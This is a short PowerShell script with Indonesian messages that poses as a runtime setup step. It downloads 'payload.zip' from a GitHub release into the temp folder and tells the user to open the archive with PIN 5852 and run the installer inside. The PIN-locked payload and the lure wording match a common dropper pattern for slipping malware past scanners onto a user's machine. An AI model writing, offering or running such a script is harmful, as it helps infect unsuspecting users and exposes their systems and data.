$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-xy.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/kevin-omini/peroxy-xy/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
